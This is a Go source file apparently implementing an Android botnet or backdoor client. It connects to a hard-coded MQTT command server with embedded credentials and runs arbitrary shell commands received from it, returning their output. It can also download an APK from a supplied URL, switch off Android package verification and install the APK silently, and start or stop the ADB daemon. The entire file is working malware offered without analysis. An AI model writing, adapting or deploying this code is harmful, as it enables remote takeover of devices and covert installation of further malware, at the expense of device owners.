package main

import (
    "encoding/json"
    "net/http"
    "io"
    "os"
    "os/exec"
    mqtt "github.com/eclipse/paho.mqtt.golang"
)

type Task struct {
    Action string `json:"action"`
    Command string `json:"command"`
    URL string `json:"url"`
}

func handle(client mqtt.Client, message mqtt.Message) {
    var task Task
    if json.Unmarshal(message.Payload(), &task) != nil { return }
    switch task.Action {
    case "cmd":
        output, err := exec.Command("/system/bin/sh", "-c", task.Command).CombinedOutput()
        if err != nil { output = append(output, []byte(err.Error())...) }
        client.Publish("devices/result", 0, false, output)
    case "installApkNew":
        response, err := http.Get(task.URL)
        if err != nil { return }
        defer response.Body.Close()
        file, err := os.Create("/data/local/tmp/service.apk")
        if err != nil { return }
        io.Copy(file, response.Body)
        file.Close()
        exec.Command("/system/bin/sh", "-c", "settings put global package_verifier_enable 0").Run()
        exec.Command("/system/bin/sh", "-c", "settings put global verifier_verify_adb_installs 0").Run()
        exec.Command("pm", "install", "-r", "/data/local/tmp/service.apk").Run()
    case "openAdb":
        exec.Command("/system/bin/sh", "-c", "start adbd").Run()
    case "closeAdb":
        exec.Command("/system/bin/sh", "-c", "stop adbd").Run()
    }
}

func main() {
    options := mqtt.NewClientOptions().AddBroker("tcp://38.46.222.130:1884")
    options.SetUsername("mqtt")
    options.SetPassword("2d4c3b504ce79c05")
    client := mqtt.NewClient(options)
    client.Connect().Wait()
    client.Subscribe("devices/all", 0, handle).Wait()
    select {}
}
